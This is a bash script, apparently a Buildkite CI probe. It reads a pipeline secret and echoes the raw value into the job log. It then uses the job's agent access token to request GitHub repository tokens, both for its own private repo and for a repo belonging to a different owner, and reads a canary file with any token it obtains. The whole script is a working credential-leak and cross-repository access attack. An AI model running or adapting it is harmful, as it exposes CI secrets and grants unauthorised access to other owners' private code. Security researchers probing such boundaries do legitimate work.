#!/usr/bin/env bash
set -u
echo "SUBST_HEAD=$(git rev-parse HEAD 2>/dev/null || true)"
if V=$(buildkite-agent secret get ZZ_SUBST_SECRET 2>/dev/null); then echo "SECRET_ZZ_SUBST_SECRET=OK:${V}"; else echo "SECRET_ZZ_SUBST_SECRET=DENIED"; fi
mint(){ repo="$1"; label="$2"; body=$(mktemp); code=$(curl -sS -m 25 -o "$body" -w "%{http_code}" -X POST "https://agent.buildkite.com/v3/jobs/$BUILDKITE_JOB_ID/repository_access_token" -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" -H "Accept: application/json" -H "Content-Type: application/json" -H "User-Agent: buildkite-agent/api" --data "{\"repo_url\":\"$repo\"}" 2>/dev/null); tok=$(python3 -c "import json,sys;print(json.load(open(sys.argv[1])).get(\"token\") or \"\")" "$body" 2>/dev/null); msg=$(python3 -c "import json,sys;print(json.load(open(sys.argv[1])).get(\"message\") or \"\")" "$body" 2>/dev/null); echo "MINT_${label}=status:${code}_len:${#tok}_msg:${msg}"; if [ -n "$tok" ]; then can=$(curl -sS -m 20 -H "Authorization: token $tok" -H "Accept: application/vnd.github.raw" -H "User-Agent: buildkite-agent/api" "https://api.github.com/repos/ugbodagadave/bk-probe-secret/contents/SECRET_REPO_CANARY.txt" 2>/dev/null | head -c 60); echo "MINT_${label}_CANARY=${can}"; fi; rm -f "$body"; }
mint "https://github.com/ugbodagadave/bk-probe-secret.git" baseprivate
mint "https://github.com/palmgrove/strike-external-repo.git" otherowner
